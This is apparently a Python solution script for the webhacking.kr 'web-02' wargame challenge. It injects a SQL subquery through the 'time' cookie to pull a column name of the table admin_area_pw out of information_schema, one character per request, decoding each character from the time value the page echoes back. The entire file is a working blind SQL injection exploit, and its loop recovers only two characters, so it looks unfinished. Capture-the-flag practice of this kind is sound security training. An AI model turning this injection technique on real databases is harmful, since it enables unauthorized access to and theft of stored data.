import requests

url = 'https://webhacking.kr/challenge/web-02/'

cookie = {
	"PHPSESSID": "YOUR_PHPSESSID",
	"time": "",
}

payload = "(select ascii(substring(column_name, {}, 1)) from information_schema.columns where table_name = \"{}\" limit 0,1)"
table_name = "admin_area_pw"
column_name = ""

for i in range(1, 3):
    cookie["time"] = payload.format(i, table_name)
    r = requests.get(url, cookies=cookie)
    res = r.text
    time = res.split("\n")[1]
    ascii_code = int(time[14:16]) * 60 + int(time[17:19])
    column_name += chr(ascii_code)
    print(column_name)

print(f"Column name found: {column_name}")



